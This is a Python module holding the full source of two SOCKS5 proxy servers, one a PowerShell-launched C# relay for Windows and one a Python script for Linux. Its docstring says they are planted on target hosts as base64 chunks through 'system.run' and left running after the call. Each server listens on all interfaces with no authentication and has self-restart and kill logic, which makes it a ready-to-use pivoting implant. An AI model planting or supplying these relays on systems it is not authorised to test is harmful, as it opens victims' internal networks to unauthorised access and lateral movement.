"""Embedded SOCKS5 server sources planted on target hosts by the socks module.

Both servers speak the same minimal SOCKS5 subset:
  - version 5, no-auth only, CONNECT command only
  - remote-side DNS resolution for ATYP=domain
  - multi-client, bidirectional byte pump

They are planted as base64 chunks through system.run and started with the
``nowait`` flag, so they survive the system.run call itself.

The Windows variant is a PowerShell launcher that compiles a small C# TCP
relay via Add-Type (no external dependencies on stock Windows PowerShell 5).
The Linux variant is a Python 3 standard-library script.
"""

from __future__ import annotations

WINDOWS_SERVER_PS1 = r'''param(
    [int]$Port = 7210,
    [string]$Bind = '0.0.0.0',
    [switch]$Stop
)
$ErrorActionPreference = 'Stop'
$dir = Split-Path -Parent $MyInvocation.MyCommand.Path
$pidFile = Join-Path $dir ("zpt_socks_{0}.pid" -f $Port)
$errFile = Join-Path $dir ("zpt_socks_{0}.err" -f $Port)

function Write-Err([string]$message) {
    try { Set-Content -Path $errFile -Value ((Get-Date -Format s) + ' ' + $message) } catch {}
}

function Stop-ByPidFile {
    try {
        if (Test-Path $pidFile) {
            $oldPid = [int]((Get-Content $pidFile -Raw).Trim())
            $proc = Get-Process -Id $oldPid -ErrorAction SilentlyContinue
            if ($proc) { Stop-Process -Id $oldPid -Force -ErrorAction SilentlyContinue; return $true }
        }
    } catch {}
    return $false
}

if ($Stop) {
    $killed = Stop-ByPidFile
    if (-not $killed) {
        try {
            Get-CimInstance Win32_Process -Filter "name='powershell.exe'" |
                Where-Object {
                    $_.CommandLine -and
                    $_.CommandLine.Contains('zpt_socks_server.ps1') -and
                    $_.CommandLine -notmatch '-Stop' -and
                    $_.ProcessId -ne $PID
                } |
                ForEach-Object { Stop-Process -Id $_.ProcessId -Force -ErrorAction SilentlyContinue; $script:killed = $true }
        } catch {}
    }
    Remove-Item -Path $pidFile -ErrorAction SilentlyContinue
    exit 0
}

# Replace any previous instance on this port (idempotent restart).
Stop-ByPidFile | Out-Null

try {
$cs = @'
using System;
using System.Diagnostics;
using System.IO;
using System.Net;
using System.Net.Sockets;
using System.Text;
using System.Threading;

namespace ZptSocks {
    public static class SocksServer {
        public static void Run(string bind, int port, string pidFile) {
            var listener = new TcpListener(IPAddress.Parse(bind), port);
            listener.Start();
            File.WriteAllText(pidFile, Process.GetCurrentProcess().Id.ToString());
            while (true) {
                TcpClient client = null;
                try { client = listener.AcceptTcpClient(); } catch { break; }
                var worker = new Thread(delegate() { Handle(client); });
                worker.IsBackground = true;
                worker.Start();
            }
        }

        static void Handle(TcpClient client) {
            NetworkStream cs = null;
            TcpClient remote = null;
            try {
                client.NoDelay = true;
                cs = client.GetStream();
                cs.ReadTimeout = 30000;
                if (cs.ReadByte() != 5) { return; }
                int count = cs.ReadByte();
                if (count <= 0) { return; }
                byte[] methods = new byte[count];
                if (!ReadFull(cs, methods)) { return; }
                bool noAuth = false;
                foreach (byte m in methods) { if (m == 0) { noAuth = true; break; } }
                cs.Write(new byte[] { 5, noAuth ? (byte)0 : (byte)255 }, 0, 2);
                if (!noAuth) { return; }
                byte[] head = new byte[4];
                if (!ReadFull(cs, head)) { return; }
                if (head[0] != 5 || head[1] != 1) { SendReply(cs, 7); return; }
                string host;
                if (head[3] == 1) {
                    byte[] b = new byte[4];
                    if (!ReadFull(cs, b)) { return; }
                    host = new IPAddress(b).ToString();
                } else if (head[3] == 3) {
                    int len = cs.ReadByte();
                    if (len <= 0) { return; }
                    byte[] b = new byte[len];
                    if (!ReadFull(cs, b)) { return; }
                    host = Encoding.ASCII.GetString(b);
                } else if (head[3] == 4) {
                    byte[] b = new byte[16];
                    if (!ReadFull(cs, b)) { return; }
                    host = new IPAddress(b).ToString();
                } else { SendReply(cs, 8); return; }
                byte[] portBytes = new byte[2];
                if (!ReadFull(cs, portBytes)) { return; }
                int port = (portBytes[0] << 8) | portBytes[1];
                remote = new TcpClient();
                IAsyncResult ar = remote.BeginConnect(host, port, null, null);
                if (!ar.AsyncWaitHandle.WaitOne(10000) || !remote.Connected) { SendReply(cs, 6); return; }
                try { remote.EndConnect(ar); } catch { SendReply(cs, 5); return; }
                cs.ReadTimeout = Timeout.Infinite;
                SendReply(cs, 0);
                NetworkStream rs = remote.GetStream();
                rs.ReadTimeout = Timeout.Infinite;
                var upstream = new Thread(delegate() { Copy(cs, rs); });
                upstream.IsBackground = true;
                upstream.Start();
                Copy(rs, cs);
            } catch {}
            finally {
                try { client.Close(); } catch {}
                try { if (remote != null) { remote.Close(); } } catch {}
            }
        }

        static void Copy(NetworkStream input, NetworkStream output) {
            try {
                byte[] buffer = new byte[16384];
                while (true) {
                    int n = input.Read(buffer, 0, buffer.Length);
                    if (n <= 0) { break; }
                    output.Write(buffer, 0, n);
                    output.Flush();
                }
            } catch {}
            try { input.Close(); } catch {}
            try { output.Close(); } catch {}
        }

        static bool ReadFull(NetworkStream stream, byte[] buffer) {
            int total = 0;
            while (total < buffer.Length) {
                int n = stream.Read(buffer, total, buffer.Length - total);
                if (n <= 0) { return false; }
                total += n;
            }
            return true;
        }

        static void SendReply(NetworkStream stream, byte code) {
            byte[] reply = new byte[10];
            reply[0] = 5; reply[1] = code; reply[3] = 1;
            try { stream.Write(reply, 0, reply.Length); stream.Flush(); } catch {}
        }

    }
}
'@
    Add-Type -TypeDefinition $cs -Language CSharp
    if ($Bind -eq 'localhost') { $Bind = '127.0.0.1' }
    [ZptSocks.SocksServer]::Run($Bind, $Port, $pidFile)
} catch {
    Write-Err $_.Exception.Message
    exit 1
}
'''

LINUX_SERVER_PY = r'''#!/usr/bin/env python3
"""ZPT temporary SOCKS5 server (Python 3 standard library only)."""
import argparse
import os
import socket
import threading


def recvn(conn, size):
    data = b""
    while len(data) < size:
        chunk = conn.recv(size - len(data))
        if not chunk:
            raise ConnectionError("client closed connection")
        data += chunk
    return data


def pipe(src, dst):
    try:
        while True:
            data = src.recv(16384)
            if not data:
                break
            dst.sendall(data)
    except OSError:
        pass
    finally:
        try:
            dst.shutdown(socket.SHUT_WR)
        except OSError:
            pass


def reply(conn, code):
    try:
        conn.sendall(bytes([5, code, 0, 1, 0, 0, 0, 0, 0, 0]))
    except OSError:
        pass


def resolve_host(raw):
    try:
        return raw.decode("idna")
    except Exception:
        return raw.decode("latin-1")


def handle(client):
    remote = None
    try:
        client.settimeout(30)
        if recvn(client, 1)[0] != 5:
            return
        count = recvn(client, 1)[0]
        methods = recvn(client, count) if count else b""
        client.sendall(b"\x05" + (b"\x00" if 0 in methods else b"\xff"))
        if 0 not in methods:
            return
        head = recvn(client, 4)
        if head[0] != 5 or head[1] != 1:
            reply(client, 7)
            return
        atyp = head[3]
        if atyp == 1:
            host = socket.inet_ntoa(recvn(client, 4))
        elif atyp == 3:
            host = resolve_host(recvn(client, recvn(client, 1)[0]))
        elif atyp == 4:
            host = socket.inet_ntop(socket.AF_INET6, recvn(client, 16))
        else:
            reply(client, 8)
            return
        port = int.from_bytes(recvn(client, 2), "big")
        client.settimeout(None)
        try:
            remote = socket.create_connection((host, port), timeout=10)
        except OSError:
            reply(client, 5)
            return
        reply(client, 0)
        pump = threading.Thread(target=pipe, args=(client, remote), daemon=True)
        pump.start()
        pipe(remote, client)
    except (OSError, ConnectionError, ValueError):
        pass
    finally:
        for sock in (client, remote):
            if sock is not None:
                try:
                    sock.close()
                except OSError:
                    pass


def main():
    parser = argparse.ArgumentParser()
    parser.add_argument("--port", type=int, default=7210)
    parser.add_argument("--bind", default="0.0.0.0")
    parser.add_argument("--pidfile", default="")
    parser.add_argument("--stop", action="store_true")
    args = parser.parse_args()
    if args.stop:
        if args.pidfile and os.path.exists(args.pidfile):
            try:
                os.kill(int(open(args.pidfile).read().strip()), 15)
            except (OSError, ValueError):
                pass
            try:
                os.remove(args.pidfile)
            except OSError:
                pass
        return
    family = socket.AF_INET6 if ":" in args.bind else socket.AF_INET
    listener = socket.socket(family, socket.SOCK_STREAM)
    listener.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    listener.bind((args.bind, args.port))
    listener.listen(64)
    if args.pidfile:
        with open(args.pidfile, "w") as pidfile:
            pidfile.write(str(os.getpid()) + "\n")
    while True:
        try:
            client, _ = listener.accept()
        except OSError:
            break
        threading.Thread(target=handle, args=(client,), daemon=True).start()


if __name__ == "__main__":
    main()
'''
